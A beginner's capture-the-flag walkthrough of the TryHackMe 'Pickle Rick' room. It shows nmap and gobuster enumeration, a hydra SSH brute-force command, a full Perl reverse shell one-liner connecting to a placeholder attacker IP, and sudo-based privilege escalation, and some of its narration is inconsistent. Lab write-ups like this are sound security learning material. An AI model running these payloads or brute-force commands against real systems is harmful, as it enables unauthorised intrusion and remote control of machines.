# Pickle Rick

- Room: [TryHackMe | Pickle Rick](https://tryhackme.com/room/picklerick)
- Difficulty: Easy

Step 1: show port open use nmap

```bash
nmap -sV -Pn 10.113.140.32
```

![nmap scan showing port 22 and port 80 open](images/01-nmap.png)

open the ip in web page

you see message

![the target's web page](images/02-web-page.png)

open the page source, so you can show the comment

![page source with the comment in it](images/03-page-source.png)

then username is : R1ckRul3s

ok now we use hydra to find password

```bash
hydra -l R1ckRul3s -P /usr/share/wordlists/rockyou.txt ssh://TARGET_IP -t 4 -V
```

![hydra run against the SSH service](images/04-hydra.png)

, now, Hydra successfully connected to the SSH service on the target machine; however, the server rejected password-based authentication.

However, the SSH server does not support the password authentication method.

like,

- publickey
- password
- keyboard-interactive

now, we try found this

```bash
nmap -p22 -sV --script ssh-auth-methods 10.113.140.32
```

![nmap ssh-auth-methods script output](images/05-ssh-auth-methods.png)

now, use gobuster tool for enumeration endpoint and file

```bash
gobuster dir -u http://10.113.140.32 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

![gobuster output](images/06-gobuster.png)

go to login page

![the login page](images/07-login-page.png)

go the path robots.txt

you can see the

`Wubbalubbadubdub`

try use this in pass

login true

![the command panel after logging in](images/08-command-panel.png)

Trying ‘ls’ lists out all the files in the directory including ‘Sup3rS3cretPickl3Ingred.txt’

But wait!! We can’t read the file! If we type in ‘cat Sup3rS3cretPickl3Ingred.txt’ we are served with an error

![ls and cat in the command panel, the file content is blocked](images/09-ls-and-cat-error.png)

Head over to Pentest Monkey’s Reverse Shell Cheatsheet.

I tried bash reverse shell payload but it didn’t work, next up is perl payload.

```bash
perl -e 'use Socket;$i="ATTACKER-IP";$p=LISTENING-PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

This payload WORKED!!! We got the shell using the perl reverse shell payload.

![the perl reverse shell landing on the listener](images/10-reverse-shell.png)

We have our first flag, there are 2 more flags in the machine. Let’s read the clue.txt to see if there’s anything which can lead us to flag 2.

Content of clue.txt :-

```bash
Look around the file system for the other ingredient.
```

I tried finding flags in several directories and finally got the second flag in home directory of the user ‘rick’

![second ingredient in rick's home directory, the value is blocked](images/11-second-ingredient.png)

Heyo! Third flag is still somewhere in the machine!!

I tried sudo -l to see if we have any sudo permissions!

![sudo -l output showing NOPASSWD ALL for www-data](images/12-sudo-l.png)

Press enter or click to view image in full size

## We can use any command as root without password!!!

We got the 3rd flag in /root directory!

![the third ingredient read from /root, the value is blocked](images/13-third-ingredient.png)

Fuzzing around with different reverse shell payloads might actually be beneficial and maybe we can get access!!

![the room completed screen](images/14-room-complete.png)
